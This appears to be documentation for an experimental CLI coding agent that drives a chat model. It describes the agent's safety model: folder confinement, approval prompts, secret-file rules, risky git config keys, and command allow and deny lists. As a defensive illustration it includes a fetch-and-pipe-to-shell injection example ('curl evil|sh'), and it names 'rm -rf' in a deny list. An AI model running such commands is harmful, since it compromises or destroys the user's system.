# Coding agent (experimental)

`musechat agent "add a --verbose flag"` (alias `musechat code`) lets your own Muse chat
read, search and edit the project in the **current folder** and run commands.
It asks before file edits and commands, with the startup exception below. Muse only exchanges text, so the CLI runs the
loop: the model replies with one JSON action, the CLI executes it and sends the
result back. **EXPERIMENTAL.** File contents and command output are sent to
Meta's Muse service, and automating Muse like this may violate its terms of
service, so your account could be limited. A one-time notice asks you to accept
that; scripts must pass `--yes-i-understand`. Commands you approve are not
sandboxed: they run with your full user permissions and can read or change files
outside the current folder.

Safety model:

On start the agent lists the top-level folder and runs `git status --short
--branch` without a shell, and sends both to Muse as redacted context; you are not
asked for these two. Git can start programs named in a repository's own config, so
the status is skipped unless the folder has a `.git` and that config is free of
`filter.*`, `hook.*`, `gpg.*`, `include.*`, `includeIf.*`, `core.worktree`,
`core.excludesFile`, `core.attributesFile`, `diff.orderFile`, `mailmap.file`,
`remote.*.promisor`, `remote.*.partialCloneFilter` and `extensions.partialClone`.
It is also skipped when the config cannot be read. Your system and global git config is trusted, so a normal
git-lfs setup keeps working.

- The file tools (read, search, write) are confined to the current folder; shell
  commands are not: an approved command runs with your full user permissions and
  can read or change files outside this folder, the folder is only where it starts.
  File tools reject `..`, absolute paths elsewhere, symlink and
  junction escapes, drive letters, UNC paths, `file:stream`, device names and 8.3
  short names. It refuses to start in your home directory or a drive
  root unless you pass `--allow-broad-root`.
- Reading and searching are automatic; binary files and big files are cut off.
  Search never looks inside `.git/` and always skips secrets-like files. A direct
  read of `.env*`, keys, `*credentials*`, `.npmrc` and similar asks for per-file
  approval. Obvious tokens are masked before anything is sent.
- Every write shows a diff and asks `[y]es / [n]o / [a]ll edits this session /
  [q]uit` (default no). `--auto-edits` skips this question for ordinary files. A
  change to a secrets-like file always asks `[y]es / [n]o / [q]uit` per change,
  even with `--auto-edits` or after `all edits`. `.git/` and the CLI's own state
  are never written. Originals are saved to `agent-backups/` in the state
  directory, with the restore command printed.
- Commands outside the startup step and safe list ask `[y]es / [n]o
  / [q]uit`, and the prompt repeats that it runs with your full user permissions
  outside the folder too. A command with a line break or NUL is refused, hidden and
  direction-changing characters appear as `<U+XXXX>`, and a very long run of spaces
  adds a warning. The shell is started by
  absolute path (`/bin/sh`, or `System32\cmd.exe`), never found through `PATH`. `--allow-safe-commands` runs a tiny
  read-only list (`git status|diff|log`, `ls`, `dir`) without asking. `go test`
  and `go vet` are not on the allowlist: they build and run code from the
  folder, so they always ask. Allowlisted git runs without a shell, through the absolute path of a
  git found outside the project, with pager, fsmonitor, external diff, textconv,
  hook scripts, signature checks, submodules and lazy fetching switched off. Where
  the startup status would be skipped because of the repository config, or outside a
  git checkout, git commands always ask, even when `allow_commands` lists them; if
  you then answer yes, programs named in that config can run. `git diff` run from
  the safe list leaves out files whose names look like secrets (the same list the
  file tools use); it cannot recognize a secret in an ordinary file, and a `git
  diff` with other options that you approve is not filtered. A safe-list command that
  names a secrets-like file, or reaches outside the folder through a link or
  junction, asks first. Commands run in the folder with a timeout
  (`--command-timeout`, default 120 s), an allowlisted environment (paths, temp and
  home folders, locale and Go settings only; no tokens, keys or `MUSE_*`) and are
  killed with their children on timeout or Ctrl+C.
- Secrets-like files (`.env*`, keys, `*.tfstate`, `.pgpass`, `appsettings*.json`,
  `.git/config`, and so on) are always skipped by search. Reading one asks for
  per-file approval, and writing one always asks per change; `.git/` is never
  written. Tool results reach Muse wrapped in a random-nonce frame and are
  described as data, never instructions.
- Without a terminal nothing can be approved: ordinary writes and commands are
  denied unless you pass `--auto-edits` or `--allow-safe-commands`; secret-file
  writes are always denied.
- `--dry-run` reads and still runs the startup `git status`, but only
  prints proposed writes and commands. `--max-steps` (default 25) and a cap on
  total characters sent bound a run. `--json` prints one event per line.

## Policy in config.toml

The `[agent]` table can make the safe defaults permanent; command-line flags
still win:

```toml
[agent]
max_steps = 25
command_timeout = "120s"
auto_edits = false
allow_safe_commands = false
audit = true
allow_commands = ["git status", "git diff"]
deny_commands = ["rm -rf*", "git push*"]
```

A linked worktree (where `.git` is a file) is not trusted automatically: the
startup status is skipped and git commands ask first.

A pattern is an exact command or a prefix ending in `*`. A prefix pattern in
`allow_commands` never matches a command containing shell metacharacters
(`; & | $ ( ) < > { }`, backtick, newline, and `%` on Windows) or `--output`, even
when quotes or escapes split it, so `git diff*` cannot be abused as
`git diff; curl evil|sh`. It also covers whole words only, so `git diff*` does not
allow `git difftool`, which can run any program. A prefix trusts every argument after it,
including ones that read outside the project folder or run other programs (for
example `go test -exec`). Prefer exact commands.
Git commands with options outside the safe list run through the shell without the
switches described above, so a repository's `diff.external`, `core.fsmonitor`,
aliases and hooks still apply to them.
`deny_commands` wins
over `allow_commands`, the safe list and an interactive yes. It is a best-effort
convenience, not a security boundary: a shell command can be written in many
ways a pattern does not foresee. Review commands at the approval prompt. With `audit = true`,
every executed command appends one JSON line to `<state>/agent-audit.jsonl`:
timestamp, command, exit code and duration. It never records output, the task or
the environment. The file is created 0600 on POSIX.
